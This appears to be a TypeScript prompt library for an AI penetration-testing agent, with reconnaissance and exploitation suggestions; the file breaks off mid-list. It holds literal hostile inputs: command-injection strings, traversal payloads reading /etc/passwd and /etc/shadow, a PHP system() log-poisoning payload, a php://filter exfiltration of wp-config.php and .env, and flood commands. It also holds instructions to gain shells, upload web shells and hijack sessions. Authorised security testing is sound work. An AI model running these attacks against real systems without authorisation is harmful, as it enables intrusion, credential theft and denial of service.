export interface SESuggestion { label: string; prompt: string }
export interface SESection { osLabel?: string; suggestions: SESuggestion[] }
export interface SESubGroup { id: string; title: string; items: SESection[] }

// =============================================================================
// INFORMATIONAL SUGGESTION DATA
// =============================================================================

export const INFORMATIONAL_GROUPS: SESubGroup[] = [
  {
    id: 'attack_surface',
    title: 'Attack Surface Overview',
    items: [
      {
        suggestions: [
          { label: 'Full attack surface map', prompt: 'Query the graph to list all domains, subdomains, IP addresses, open ports, and running services. Organize results by domain hierarchy and highlight internet-facing assets.' },
          { label: 'Subdomain enumeration summary', prompt: 'Query the graph for all subdomains and their DNS records (A, AAAA, CNAME, MX, NS, TXT). Identify wildcard DNS, dangling CNAMEs, and potential subdomain takeover candidates.' },
          { label: 'External IP and port inventory', prompt: 'Query the graph for all IP addresses and their open ports with service/version detection. Group by IP and flag uncommon or high-risk ports (e.g., 445, 3389, 6379, 27017).' },
          { label: 'ASN and network mapping', prompt: 'Query the graph for all ASN information, IP ranges, and reverse DNS records. Map out which networks and hosting providers are in scope.' },
          { label: 'CDN and WAF detection summary', prompt: 'Query the graph for all CDN/WAF detections. Identify which assets are behind Cloudflare, Akamai, AWS CloudFront, etc., and which are directly exposed.' },
        ],
      },
    ],
  },
  {
    id: 'vuln_analysis',
    title: 'Vulnerability Analysis',
    items: [
      {
        suggestions: [
          { label: 'Critical and high severity CVEs', prompt: 'Query the graph for all vulnerabilities with CVSS >= 7.0, sorted by severity. For each, show the CVE ID, CVSS score, affected service/technology, and the host where it was found.' },
          { label: 'CISA KEV matches', prompt: 'Query the graph for all discovered CVEs, then use web_search to check which ones appear in the CISA Known Exploited Vulnerabilities catalog. List matches with their required remediation dates.' },
          { label: 'Exploitable CVEs with Metasploit modules', prompt: 'Query the graph for all CVEs found, then use web_search to identify which ones have known Metasploit exploit modules. List the module path, target service, and affected host.' },
          { label: 'Prioritized risk summary', prompt: 'Query the graph for all vulnerabilities, technologies, and exposed services. Create a prioritized risk assessment ranked by: 1) CVSS score, 2) exploit availability, 3) exposure level. Include a top-10 most critical findings table.' },
          { label: 'CVEs with public exploit code', prompt: 'Query the graph for all CVEs, then use web_search to find which have public exploit code on GitHub or ExploitDB. List the CVE, affected asset, and exploit URL for each.' },
        ],
      },
    ],
  },
  {
    id: 'tech_intel',
    title: 'Technology & Version Intelligence',
    items: [
      {
        suggestions: [
          { label: 'Outdated software inventory', prompt: 'Query the graph for all detected technologies with version numbers and CPE identifiers. Use web_search to check each for known CVEs and end-of-life status. Flag any outdated or unsupported versions.' },
          { label: 'Web server and framework versions', prompt: 'Query the graph for all web technologies (Apache, Nginx, IIS, Tomcat, WordPress, Drupal, etc.) with their versions. Identify which versions have known critical vulnerabilities.' },
          { label: 'Database and cache services', prompt: 'Query the graph for all database and cache services (MySQL, PostgreSQL, Redis, MongoDB, Memcached, Elasticsearch). List their versions, exposed ports, and whether authentication is required.' },
          { label: 'CMS and application detection', prompt: 'Query the graph for CMS platforms (WordPress, Joomla, Drupal, etc.) and web frameworks. Use web_search to find known vulnerabilities for each detected version.' },
          { label: 'Technology stack by host', prompt: 'Query the graph to build a complete technology stack (OS, web server, language, framework, database, CDN) for each host. Identify mismatches and unusual configurations.' },
        ],
      },
    ],
  },
  {
    id: 'web_recon',
    title: 'Web Application Recon',
    items: [
      {
        suggestions: [
          { label: 'Discovered endpoints and parameters', prompt: 'Query the graph for all web endpoints, their HTTP methods, parameters, and response codes. Highlight endpoints with user-input parameters that could be injection targets.' },
          { label: 'Admin panels and login pages', prompt: 'Query the graph for endpoints matching common admin/login paths (/admin, /login, /wp-admin, /manager, /console, /dashboard). Use execute_curl to verify which are accessible and identify the technology behind them.' },
          { label: 'API endpoint discovery', prompt: 'Query the graph for all endpoints that look like API routes (/api/, /v1/, /graphql, /rest/). Use execute_curl to probe a sample of them for authentication requirements, response formats, and exposed data.' },
          { label: 'Sensitive file and directory exposure', prompt: 'Use execute_curl to probe for common sensitive paths: /.git/config, /.env, /robots.txt, /sitemap.xml, /.well-known/, /backup/, /debug/, /phpinfo.php on all discovered web hosts.' },
          { label: 'Form and input analysis', prompt: 'Query the graph for all discovered parameters and forms. Categorize them by input type (search, login, upload, comment, API) and flag candidates for SQLi, XSS, SSRF, and file upload testing.' },
        ],
      },
    ],
  },
  {
    id: 'network_recon',
    title: 'Network Reconnaissance',
    items: [
      {
        suggestions: [
          { label: 'Deep Nmap scan on key targets', prompt: 'Identify the top 5 most interesting hosts from the graph (those with most services or vulnerabilities), then run execute_nmap with -sV -sC -O for detailed service detection, default script scanning, and OS fingerprinting.' },
          { label: 'UDP service discovery', prompt: 'Run execute_nmap with -sU --top-ports 50 against the primary targets to discover UDP services like DNS (53), SNMP (161), TFTP (69), NTP (123), and IPMI (623).' },
          { label: 'Quick port scan on new targets', prompt: 'Use execute_naabu to perform a fast SYN scan on all in-scope IPs, then compare results with the graph data to identify any newly discovered open ports.' },
          { label: 'SMB and NetBIOS enumeration', prompt: 'Run execute_nmap with --script smb-enum-shares,smb-enum-users,smb-os-discovery,smb-security-mode against any hosts with port 445/139 open. Report accessible shares and security configuration.' },
          { label: 'Nmap NSE vulnerability scripts', prompt: 'Run execute_nmap with --script vuln against the top targets to discover additional vulnerabilities not found by Nuclei. Compare with existing graph data to identify new findings.' },
        ],
      },
    ],
  },
  {
    id: 'cred_exposure',
    title: 'Credential & Secret Exposure',
    items: [
      {
        suggestions: [
          { label: 'GitHub leaked secrets inventory', prompt: 'Query the graph for all GitHub secrets found (API keys, tokens, passwords, private keys). Categorize by type, affected service, and assess which ones could still be valid.' },
          { label: 'Validate leaked credentials', prompt: 'Query the graph for all discovered GitHub secrets and credentials. Use execute_curl or execute_code to test which API keys and tokens are still active without triggering rate limits.' },
          { label: 'Brute-forceable service inventory', prompt: 'Query the graph for all services that expose authentication (SSH, FTP, RDP, SMB, MySQL, PostgreSQL, HTTP Basic/Form Auth, Tomcat Manager). List host, port, and service type for each.' },
          { label: 'Default credential lookup', prompt: 'Query the graph for all discovered services and technologies. Use web_search to look up default credentials for each vendor/product, then compile a list of default username/password pairs to test.' },
        ],
      },
    ],
  },
  {
    id: 'tls_security',
    title: 'TLS & Security Configuration',
    items: [
      {
        suggestions: [
          { label: 'TLS certificate audit', prompt: 'Query the graph for all TLS certificates. Report expired or soon-to-expire certs, self-signed certs, wildcard certs, weak key sizes, and JARM fingerprint anomalies.' },
          { label: 'HTTP security headers analysis', prompt: 'Query the graph for all security headers (CSP, X-Frame-Options, X-Content-Type-Options, HSTS, Referrer-Policy, Permissions-Policy). Flag missing or misconfigured headers per host.' },
          { label: 'SSL/TLS weakness scan', prompt: 'Run execute_nmap with --script ssl-enum-ciphers on all HTTPS hosts. Identify weak ciphers (RC4, DES, export), deprecated protocols (SSLv3, TLS 1.0/1.1), and missing features like PFS.' },
          { label: 'CORS and cookie security audit', prompt: 'Use execute_curl to check CORS headers (Access-Control-Allow-Origin) and cookie attributes (Secure, HttpOnly, SameSite) on all discovered web applications. Flag overly permissive configurations.' },
        ],
      },
    ],
  },
  {
    id: 'osint_research',
    title: 'OSINT & Research',
    items: [
      {
        suggestions: [
          { label: 'Research top CVEs in depth', prompt: 'Query the graph for the 5 highest CVSS vulnerabilities. For each, use web_search to find: exploit PoCs, Metasploit modules, affected versions, patch status, and real-world exploitation reports.' },
          { label: 'Search for exploit PoCs', prompt: 'Query the graph for all CVEs found, then use web_search to search GitHub and ExploitDB for proof-of-concept exploit code. Summarize available PoCs with links and assess reliability.' },
          { label: 'Searchsploit local lookup', prompt: 'Query the graph for all technologies and versions, then use kali_shell to run searchsploit against each technology/version combination. Report all matching exploits from ExploitDB.' },
          { label: 'CVE exploit chain analysis', prompt: 'Query the graph for all vulnerabilities on each host. Use web_search to research whether any combination of findings could be chained into a multi-step attack (e.g., info disclosure + auth bypass + RCE).' },
          { label: 'Show the leaked one-time links seen on urlscan', prompt: "Query the graph for Vulnerability nodes with source 'urlscan_leak' and type 'leaked_one_time_link'. For each, show the host, link_kind, the masked url, link_count and last_seen. These are public urlscan records, never opened by RedAmon: do not request them; explain the risk and how to check a link's lifetime with a test account." },
          { label: 'Which hosts serve problem pages?', prompt: "Query the graph for problem pages, from urlscan's history (Vulnerability source 'urlscan_leak' with a type ending in '_seen') and live (source 'security_check' with type open_console, debug_page, unfinished_installer, dev_server, directory_listing, defaced_page, takeover_error_page or test_certificate). Group by host, show the type, problem, matched title or header, severity and whether it is history or live." },
          { label: 'Which origins were found through urlscan?', prompt: "Query the graph for (Subdomain)-[r:HAS_ORIGIN]->(IP) where r.origin_source starts with 'urlscan'. For each, show the fronted host, the origin IP, the confidence and the waf_bypass Vulnerability's file_match and urlscan_seen_at." },
        ],
      },
    ],
  },
  {
    id: 'shodan_dork',
    title: 'Shodan & Google Dork OSINT',
    items: [
      {
        osLabel: 'Shodan',
        suggestions: [
          { label: 'Full Shodan host profile', prompt: 'Use shodan with action="host" on all in-scope IP addresses to get detailed info: open ports, service banners, SSL certificates, known CVEs, OS detection, and organization. Compare findings with the graph data to identify gaps.' },
          { label: 'Search for exposed services in target org', prompt: 'Use shodan with action="search" and query "org:<target-organization>" to discover all internet-facing devices belonging to the target. Identify shadow IT, forgotten servers, and services not found by active scanning.' },
          { label: 'Find vulnerable hosts (has_vuln filter)', prompt: 'Use shodan with action="search" and query "net:<target-range> has_vuln:true" to find hosts with known CVEs. Cross-reference with graph data to prioritize exploitation targets.' },
          { label: 'Subdomain discovery via Shodan DNS', prompt: 'Use shodan with action="dns_domain" on the target domain to enumerate subdomains and DNS records. Compare with graph data to find subdomains missed by other recon tools.' },
          { label: 'Reverse DNS on target IPs', prompt: 'Use shodan with action="dns_reverse" on all discovered IP addresses to find hostnames and identify shared hosting or virtual hosts that could expand the attack surface.' },
          { label: 'Count exposed services before deep scan', prompt: 'Use shodan with action="count" and queries like "net:<range> port:22", "net:<range> port:3389", "net:<range> port:445" to estimate the attack surface size without consuming search credits.' },
        ],
      },
      {
        osLabel: 'Google Dork',
        suggestions: [
          { label: 'Find exposed sensitive files', prompt: 'Use google_dork with query "site:<target-domain> filetype:sql OR filetype:env OR filetype:log OR filetype:bak OR filetype:conf" to discover publicly indexed sensitive files like database dumps, environment configs, and logs.' },
          { label: 'Discover admin panels and login pages', prompt: 'Use google_dork with query "site:<target-domain> inurl:admin OR inurl:login OR inurl:dashboard OR inurl:console OR intitle:\\"admin panel\\"" to find exposed management interfaces indexed by Google.' },
          { label: 'Find directory listings', prompt: 'Use google_dork with query "site:<target-domain> intitle:\\"index of /\\" OR intitle:\\"directory listing\\"" to discover open directory listings that may expose sensitive files, source code, or backups.' },
          { label: 'Discover exposed API docs and endpoints', prompt: 'Use google_dork with query "site:<target-domain> inurl:swagger OR inurl:api-docs OR inurl:graphql OR filetype:json \\"openapi\\"" to find publicly indexed API documentation and endpoint schemas.' },
          { label: 'Find configuration and credential leaks', prompt: 'Use google_dork with query "site:<target-domain> filetype:xml OR filetype:yaml OR filetype:ini OR filetype:cfg \\"password\\" OR \\"secret\\" OR \\"api_key\\"" to discover leaked configuration files containing credentials.' },
          { label: 'Discover error pages with stack traces', prompt: 'Use google_dork with query "site:<target-domain> \\"stack trace\\" OR \\"fatal error\\" OR \\"exception\\" OR \\"debug\\" OR \\"traceback\\"" to find error pages that leak internal paths, framework versions, and database details.' },
          { label: 'Find exposed Git and SVN repositories', prompt: 'Use google_dork with query "site:<target-domain> inurl:.git OR inurl:.svn OR inurl:.hg OR intitle:\\"index of /.git\\"" to discover exposed version control repositories that may contain source code and secrets.' },
          { label: 'Comprehensive dork sweep', prompt: 'Run a comprehensive Google dork sweep against the target domain: search for exposed files (sql, env, log, bak), admin panels, directory listings, error pages, API docs, and git repos. Compile all findings into a prioritized report.' },
        ],
      },
    ],
  },
  {
    id: 'active_verify',
    title: 'Active Verification',
    items: [
      {
        suggestions: [
          { label: 'Nuclei verification of top CVEs', prompt: 'Query the graph for the 10 highest severity vulnerabilities, then use execute_nuclei to re-verify each one with targeted template IDs. Confirm which are true positives and provide proof.' },
          { label: 'Probe for exposed admin interfaces', prompt: 'Use execute_curl to probe all discovered web hosts for common admin paths (/admin, /manager/html, /wp-admin, /phpmyadmin, /console). Record response codes, redirects, and page content.' },
          { label: 'Version fingerprinting via curl', prompt: 'Use execute_curl to collect detailed HTTP response headers and body content from all web servers. Extract exact version strings from Server headers, X-Powered-By, generator meta tags, and error pages.' },
          { label: 'Nuclei full template scan', prompt: 'Run execute_nuclei with a broad template set (cves, misconfiguration, exposure, default-logins) against the top 3 targets. Report all findings categorized by severity.' },
          { label: 'Test for path traversal', prompt: 'Use execute_curl to test path traversal payloads (../../../etc/passwd, ..\\\\..\\\\..\\\\windows\\\\win.ini) against all discovered web endpoints that accept file path parameters. Report any successful reads.' },
        ],
      },
    ],
  },
]

// =============================================================================
// EXPLOITATION SUGGESTION DATA
// =============================================================================

export const EXPLOITATION_GROUPS: SESubGroup[] = [
  {
    id: 'cve_exploit',
    title: 'CVE (MSF)',
    items: [
      {
        suggestions: [
          { label: 'Exploit the most critical CVE', prompt: 'Query the graph for the highest CVSS vulnerability with a known Metasploit module. Set up and launch the exploit using metasploit_console to gain a remote shell on the target.' },
          { label: 'Exploit a critical CVE and open a session', prompt: 'Find the most critical CVE on the target, exploit it with Metasploit, and open a Meterpreter shell session. Confirm the session is stable and report the access level obtained.' },
          { label: 'Exploit a known RCE vulnerability', prompt: 'Query the graph for Remote Code Execution (RCE) CVEs, select the most promising one, search for its Metasploit module, configure it, and exploit the target to gain a shell.' },
          { label: 'Chain vulnerabilities for RCE', prompt: 'Analyze all discovered vulnerabilities on the target. Chain multiple lower-severity findings together (e.g., info disclosure + auth bypass + injection) to achieve remote code execution.' },
          { label: 'Exploit a web server CVE', prompt: 'Query the graph for CVEs affecting web servers (Apache, Nginx, IIS, Tomcat). Find the Metasploit module, configure it for the target, and exploit it to gain a shell.' },
        ],
      },
    ],
  },
  {
    id: 'supply_chain_cicd',
    title: 'CI/CD and Supply Chain',
    items: [
      {
        suggestions: [
          { label: 'Workflows a stranger can start', prompt: 'Read the workflows of https://github.com/OWNER/REPO and tell me whether somebody outside the project can run their text or code in them. Report only.' },
          { label: 'Who can change a release', prompt: 'Follow the release of https://github.com/OWNER/REPO from the build to the download and check who can write to each place. Read only, upload nothing.' },
          { label: 'Packages that can be taken over', prompt: 'Check the packages https://github.com/OWNER/REPO installs: free names and maintainers whose mail domain is gone. Register and publish nothing.' },
          { label: 'Confirm recon\'s package leads', prompt: 'Take the dependency confusion findings in the graph and check each one against the manifests and the registry settings of https://github.com/OWNER/REPO.' },
          { label: 'Libraries really reached', prompt: 'Which vulnerable libraries in the lockfile of https://github.com/OWNER/REPO are used by the running app? Prove one with a harmless request and downgrade the rest.' },
          { label: 'Update channel', prompt: 'Check how the desktop client of https://github.com/OWNER/REPO updates itself: where the file comes from, and whether a signature is checked before it is installed.' },
        ],
      },
    ],
  },
  {
    id: 'brute_force',
    title: 'Credential Testing',
    items: [
      {
        suggestions: [
          { label: 'Test SSH credentials and explore the server', prompt: 'Use execute_hydra to test SSH credentials on the target using common username/password lists. Once access is gained, enumerate sensitive files, users, and configuration.' },
          { label: 'Test default credentials on all services', prompt: 'Query the graph for all services with authentication (Tomcat, Jenkins, phpMyAdmin, databases, FTP, SSH). Use execute_hydra and execute_curl to test default and common credentials on each.' },
          { label: 'Leverage GitHub secrets to access the server', prompt: 'Query the graph for GitHub secrets (credentials, API keys, tokens). Use any discovered credentials to attempt SSH, FTP, database, or web admin access. Report what access was gained.' },
          { label: 'Test web login form credentials', prompt: 'Query the graph for login form endpoints. Use execute_hydra with http-post-form to test credentials using common wordlists. Report any successful logins.' },
          { label: 'Database credential testing', prompt: 'Query the graph for exposed database ports (MySQL 3306, PostgreSQL 5432, MSSQL 1433, MongoDB 27017). Use execute_hydra to test common credentials, then connect and enumerate databases.' },
          { label: 'FTP anonymous and credential testing', prompt: 'Query the graph for all FTP services. Test for anonymous access first, then use execute_hydra to test common credentials. Enumerate any accessible files and directories.' },
        ],
      },
    ],
  },
  {
    id: 'web_attacks',
    title: 'Web Application Attacks',
    items: [
      {
        suggestions: [
          { label: 'Exploit SQL injection on web forms', prompt: 'Query the graph for web endpoints with input parameters. Use kali_shell with sqlmap to test for SQL injection vulnerabilities, then extract database schema, tables, and sensitive data.' },
          { label: 'Upload a web shell via file upload', prompt: 'Query the graph for file upload endpoints. Craft and upload a PHP/JSP/ASPX web shell using execute_curl with various bypass techniques (extension tricks, content-type manipulation). Confirm remote command execution.' },
          { label: 'Test for command injection', prompt: 'Query the graph for endpoints with parameters that could interact with OS commands. Use execute_curl to test command injection payloads (;id, |whoami, $(id), `id`). Escalate any confirmed injection to a reverse shell.' },
          { label: 'Check the debug consoles recon found, without exploiting them', prompt: 'Query the graph for the Route Exposure findings on debug consoles and endpoints: Vulnerability nodes with source route_exposure and exposure_kind debug_console or debug_endpoint. For each, check with GET or HEAD only whether the console is reachable without credentials and which framework serves it. Never POST to an actuator path, never guess a console PIN, and record each proof with its exact finding id.' },
          { label: 'Prove the SSRF leads recon found', prompt: 'Query the graph for the pending SSRF leads of the Injection Point Scan: Vulnerability nodes with source injection_point_scan, injection_class ssrf and needs_agent_confirmation true that no ChainFinding confirms yet, highest confidence first. For each, put an out-of-band callback address in the field and show that the request came from the server itself, not from a browser. Then check whether the answer returns the fetched content and whether line breaks in the value are passed on. Record each proof with its exact finding id, and report a lead you cannot prove as not proven.' },
          { label: 'Exploit SSRF vulnerabilities', prompt: 'Query the graph for endpoints that accept URL parameters. Use execute_curl to test SSRF payloads targeting internal services (http://127.0.0.1, http://169.254.169.254 for cloud metadata, internal admin panels).' },
          { label: 'Test for directory traversal and LFI', prompt: 'Query the graph for endpoints with file path parameters. Use execute_curl to test directory traversal payloads to read /etc/passwd, /etc/shadow, application config files, and attempt LFI to RCE via log poisoning.' },
          { label: 'Exploit XSS for session hijacking', prompt: 'Query the graph for endpoints with reflected or stored XSS potential. Craft XSS payloads using execute_curl to test for JavaScript execution and demonstrate session cookie theft.' },
        ],
      },
    ],
  },
  {
    id: 'dos',
    title: 'Availability Testing',
    items: [
      {
        suggestions: [
          { label: 'Test service availability (auto-select best vector)', prompt: 'Perform an availability test against the target. Analyze the discovered services and vulnerabilities from the graph, select the most effective test vector (known CVE, HTTP application, Layer 4 flood, or application logic), execute the test, and verify the service impact.' },
          { label: 'Test web server resilience', prompt: 'Test the web server resilience on the target. Choose the best approach based on the server type and version - try slowloris, slow POST, known CVE modules, or crafted crash requests. Verify the service impact.' },
          { label: 'Stress test target service availability', prompt: 'Test the resilience of the target service to availability disruption. Try multiple test vectors (up to the configured max attempts), document which ones succeed and which fail, and report whether the service is resilient or vulnerable.' },
        ],
      },
      {
        osLabel: 'Known CVE Availability Tests',
        suggestions: [
          { label: 'Test RDP resilience via MS12-020', prompt: 'Use Metasploit auxiliary/dos/windows/rdp/ms12_020_maxchannelids to test the RDP service on the target. First verify vulnerability with nmap --script rdp-ms12-020, then execute the module and verify the service impact.' },
          { label: 'Test IIS via MS15-034 (HTTP.sys)', prompt: 'Use Metasploit auxiliary/dos/http/ms15_034_ulonglongadd to test IIS on the target via the HTTP.sys Range header vulnerability. Verify the web server availability impact.' },
          { label: 'Test Apache via Range header', prompt: 'Use Metasploit auxiliary/dos/http/apache_range_dos to test an Apache web server (< 2.2.21) by sending overlapping Range header requests. Verify the service impact.' },
          { label: 'Search for availability test modules for target service', prompt: 'Search Metasploit for DoS modules matching the target service (search auxiliary/dos/<service>). Select the most applicable module, configure it, and execute to test the service.' },
        ],
      },
      {
        osLabel: 'HTTP Application Testing',
        suggestions: [
          { label: 'Slowloris (incomplete headers)', prompt: 'Use slowhttptest in Slowloris mode (-H) to test the web server connection pool by sending incomplete HTTP headers. Keep connections open and verify the web server availability impact.' },
          { label: 'Slow POST body (R.U.D.Y.)', prompt: 'Use slowhttptest in Slow POST mode (-B) to send HTTP POST requests with an extremely slow body transmission rate. Target form endpoints and verify the web server availability impact.' },
          { label: 'Range header test', prompt: 'Use slowhttptest in Range mode (-R) to send requests with multiple overlapping Range header values, testing server memory handling. Verify the Apache web server availability impact.' },
          { label: 'Hash collision test (PHP/Java/Python)', prompt: 'Use Metasploit auxiliary/dos/http/hashcollision_dos to send crafted POST parameters that trigger hash collision in the web framework, consuming CPU. Verify the application availability impact.' },
        ],
      },
      {
        osLabel: 'Layer 4 Flooding',
        suggestions: [
          { label: 'TCP SYN flood test', prompt: 'Use hping3 with SYN flood mode (hping3 -S --flood) against the target port to test its connection state table resilience. Run for the configured duration and verify the service availability impact.' },
          { label: 'UDP flood test', prompt: 'Use hping3 in UDP flood mode (hping3 --udp --flood) against the target UDP service (DNS, SNMP). Verify the service availability impact.' },
          { label: 'ICMP flood test', prompt: 'Use hping3 in ICMP flood mode (hping3 --icmp --flood) to test the target network link saturation resilience. Verify the availability impact on services.' },
        ],
      },
      {
        osLabel: 'Application Logic DoS',
        suggestions: [
          { label: 'ReDoS (regex backtracking test)', prompt: 'Identify an endpoint that processes regex input. Use execute_code (Python) to craft a regex-bomb payload that causes catastrophic backtracking, then send it to the endpoint and verify it hangs or times out.' },
          { label: 'XML entity expansion test', prompt: 'Use execute_code (Python) to craft an XML billion laughs payload (nested entity expansion) and POST it to an endpoint that parses XML. Verify the server availability impact.' },
          { label: 'GraphQL depth/complexity test', prompt: 'Use execute_code (Python) to craft a deeply nested GraphQL query that exceeds the server query depth limit. Send it to the GraphQL endpoint and verify it causes excessive resource consumption.' },
          { label: 'Resource exhaustion via API test', prompt: 'Use execute_code (Python) to send rapid concurrent requests to an expensive API endpoint (large file generation, complex queries, heavy computation). Verify the service availability impact.' },
        ],
      },
      {
        osLabel: 'Single-Request Crash',
        suggestions: [
          { label: 'Range header overflow test', prompt: 'Use execute_curl to send a request with an oversized Range header value (bytes=0-18446744073709551615) to test for an integer overflow vulnerability in the web server. Verify the service availability impact.' },
          { label: 'Malformed Content-Length test', prompt: 'Use execute_curl to send a POST request with an absurdly large Content-Length header to test the web server memory allocation handling. Verify the service availability impact.' },
          { label: 'Header size limit test', prompt: 'Use execute_curl to send a request with an extremely large custom header (10KB+) to test the web server header buffer handling. Verify the service availability impact.' },
        ],
      },
    ],
  },
  {
    id: 'client_side_dom',
    title: 'Client-Side DOM Attacks',
    items: [
      {
        suggestions: [
          { label: 'Values in API paths', prompt: 'Which values of the page\'s address end up in the path of a request the web app sends? Open the main pages once and list them' },
          { label: 'Client-side path traversal', prompt: 'Can a link make the web app\'s own script ask for another address of the API? Show it in the browser, with a control' },
          { label: 'A link and a changing request', prompt: 'Can a link send the request behind a button to another function, in spite of the CSRF token? Catch the request, send nothing' },
          { label: 'A file as an answer', prompt: 'Could the app take a file of another user for an answer of its API? Show in the browser what the page does with it' },
          { label: 'DOM clobbering', prompt: 'Can formatted text replace a global variable that the page\'s script reads?' },
          { label: 'Late answers', prompt: 'When two items are clicked quickly, can a button act on the wrong one? Use two items of my own account' },
        ],
      },
    ],
  },
  {
    id: 'cross_origin_attacks',
    title: 'Cross-Origin Attacks',
    items: [
      {
        suggestions: [
          { label: 'Can another site change something?', prompt: 'Can a page on another website change a setting of a signed-in user? Use our two test accounts and put back what you change' },
          { label: 'Is the form token tied to the user?', prompt: 'Is the form token of one user accepted for another user?' },
          { label: 'Who may listen to the WebSocket?', prompt: 'Can another website open our WebSocket for a signed-in user and read what comes back?' },
          { label: 'Injected HTML without script', prompt: 'Scripts are blocked on this page. Can injected markup or CSS still carry a private value out?' },
          { label: 'Can a search be spied on?', prompt: 'Can another website find out whether a signed-in user has a certain entry in the search?' },
          { label: 'How do our cookies travel?', prompt: 'Which of our login cookies go along when another website opens or sends something?' },
        ],
      },
    ],
  },
  {
    id: 'orm_nosql_injection',
    title: 'ORM / NoSQL Injection',
    items: [
      {
        suggestions: [
          { label: 'Filter on a hidden field', prompt: 'Check the list and search endpoints for an ORM leak: can I filter by a field the response does not show? Prove it with a true and a false condition, and stop at the yes/no proof.' },
          { label: 'JSON where object', prompt: 'Find requests whose JSON body carries a where, filter or orderBy object and test whether it reaches related tables such as the owner\'s account. Do not read any value.' },
          { label: 'GraphQL filter vs output type', prompt: 'Compare the GraphQL filter inputs with the fields each type returns, and prove whether a field that can only be filtered leaks through the result.' },
          { label: 'MongoDB operators on the login', prompt: 'Test the login for NoSQL operator injection with the test account I give you: put the operator in the password only, and show the true and false requests.' },
          { label: 'Operators in form and JSON', prompt: 'Test the search and lookup parameters for MongoDB operators, as JSON, as form fields and in the query string.' },
          { label: 'Sort by a hidden field', prompt: 'Check whether any list can be sorted by a field it does not return, and whether the order reveals something about it.' },
        ],
      },
    ],
  },
  {
    id: 'deserialization',
    title: 'Insecure Deserialization',
    items: [
      {
        suggestions: [
          { label: 'Confirm recon serialized-object candidates', prompt: 'Query the graph for pending serialized-object candidates: MATCH (e)-[:HAS_VULNERABILITY]->(v:Vulnerability {source: "serialized_scan"}) WHERE v.needs_agent_confirmation = true AND NOT (:ChainFinding)-[:CONFIRMS]->(v) RETURN v.id, v.deser_format, v.deser_transport, v.deser_location, v.matched_at ORDER BY v.id LIMIT 50. For each, pull the original request with the traffic tools and prepare a non-destructive oracle for the channels this project enables.' },
          { label: 'Prove a Java sink with a URLDNS oracle', prompt: 'For a native_java candidate, start interactsh-client in kali_shell, mint a ysoserial URLDNS blob pointed at the registered domain (no gadget library needed), deliver it to the sink via the original transport (cookie or body), and watch for the DNS hit. A hit confirms the sink deserializes attacker bytes with zero impact.' },
          { label: 'Prove a Python pickle sink with a DNS oracle', prompt: 'For a python_pickle candidate, build a pickle whose __reduce__ triggers only a DNS lookup to your interactsh domain, deliver it to the sink, and confirm the callback. Do not run a command gadget; the DNS oracle is the confirmation.' },
          { label: 'Fingerprint the serializer before forging', prompt: 'Decode the candidate blob with execute_code to confirm the format from its magic prefix (Java rO0AB / AC ED, .NET AAEAAAD/////, pickle gASV/gAJ, Ruby 04 08, PHP O:/a:) and extract embedded class names, so the gadget choice matches the real runtime. Black-box only.' },
          { label: 'Report a confirmed candidate so it promotes', prompt: 'After the out-of-band oracle lands, report the finding with finding_type="vulnerability_confirmed" AND related_finding_ids set to the exact candidate id you captured, then re-query the candidate to confirm an incoming CONFIRMS edge now exists. Without the proof-typed finding_type and the exact id the candidate never promotes.' },
        ],
      },
    ],
  },
  {
    id: 'template_injection',
    title: 'Template Injection',
    items: [
      {
        suggestions: [
          { label: 'Test a preview field for SSTI', prompt: 'Test the newsletter signature preview for server-side template injection and name the engine.' },
          { label: 'Blind template injection', prompt: 'The notification form never shows what I type. Check whether the subject field is a blind template injection.' },
          { label: 'Formula field running JavaScript', prompt: 'Find out whether the server evaluates the pricing formula field as JavaScript.' },
          { label: 'Confirm recon\'s SSTI findings', prompt: 'Confirm the template injection findings recon left in the graph, one by one.' },
          { label: 'Expression in an error message', prompt: 'Check whether the validation error on the date filter evaluates an expression such as SpEL.' },
        ],
      },
    ],
  },
  {
    id: 'path_traversal',
    title: 'Path Traversal / LFI / RFI',
    items: [
      {
        suggestions: [
          { label: 'Probe download endpoints for path traversal', prompt: 'Query the graph for endpoints with file or path parameters (file=, path=, download=, export=, view=). Use execute_curl to send canonical traversal payloads (../../../../etc/hosts on Unix, ..\\\\..\\\\..\\\\Windows\\\\win.ini on Windows) and confirm a content match against a control read of an in-root file from the same endpoint.' },
          { label: 'Bypass naive ../ filter via encoding', prompt: 'For the candidate endpoint identified earlier, escalate when plain ../ is filtered: try URL-encoded slashes (..%2f), encoded dots (%2e%2e%2f), double-encoded variants (..%252f), the ....// double-dot fold, and the /static/..;/ nginx parser-mismatch. Report which form the WAF or normaliser missed.' },
          { label: 'PHP wrapper source disclosure', prompt: 'When the target is PHP and basic traversal is filtered, use execute_curl with php://filter/convert.base64-encode/resource=index.php (and wp-config.php, .env) to exfiltrate source verbatim. Decode the base64 via execute_code and surface DB credentials, SECRET_KEY, and included files.' },
          { label: 'Blind LFI / RFI via interactsh OOB', prompt: 'Start interactsh-client in kali_shell, capture the registered domain, then test the inclusion sink with http://REGISTERED_DOMAIN/ probes plus //REGISTERED_DOMAIN/ and ftp://REGISTERED_DOMAIN/ variants. A DNS hit confirms reachability; an HTTP hit confirms remote inclusion.' },
          { label: 'Log poisoning chain to RCE', prompt: 'Identify a writable web-server log via path traversal (var/log/apache2/access.log or var/log/nginx/access.log). Send a request with a User-Agent of <?php system($_GET[\\\"c\\\"]); ?> via execute_curl, then include the log through the LFI sink with &c=id appended. Capture the command output.' },
          { label: 'Fuzz hidden file parameters with ffuf', prompt: 'Use execute_arjun on the candidate endpoint to surface hidden file/path/template parameters, then run execute_ffuf with the raft-medium-directories wordlist as FUZZ values to enumerate which paths the sink will read. Filter on response size and code.' },
          { label: 'Run Nuclei LFI templates', prompt: 'Run execute_nuclei -u http://TARGET -tags lfi,fileinclusion,traversal -severity critical,high,medium against the target to surface known LFI / path-traversal CVEs and template patterns. Cross-reference findings with the graph.' },
          { label: 'Prove the exposed .git and .env files recon found', prompt: 'Query the graph for the Route Exposure findings on files: Vulnerability nodes with source route_exposure and exposure_kind in vcs_exposure, env_file, config_file, backup_file or secret_in_response that no ChainFinding confirms yet. For each, write the response to a file with execute_curl and read it with one execute_code script that prints only key names, counts and 8-character hash prefixes, never a value. Record each proof with its exact finding id.' },
        ],
      },
    ],
  },
  {
    id: 'race_condition',
    title: 'Race Conditions',
    items: [
      {
        suggestions: [
          { label: 'Coupon at the same moment', prompt: 'Check whether my test coupon can be applied twice when two requests arrive together. Ask me for the code and a test account, and put the cart back.' },
          { label: 'One login code, two sessions', prompt: 'Check whether one of my own login codes opens two sessions when it is sent twice at the same time.' },
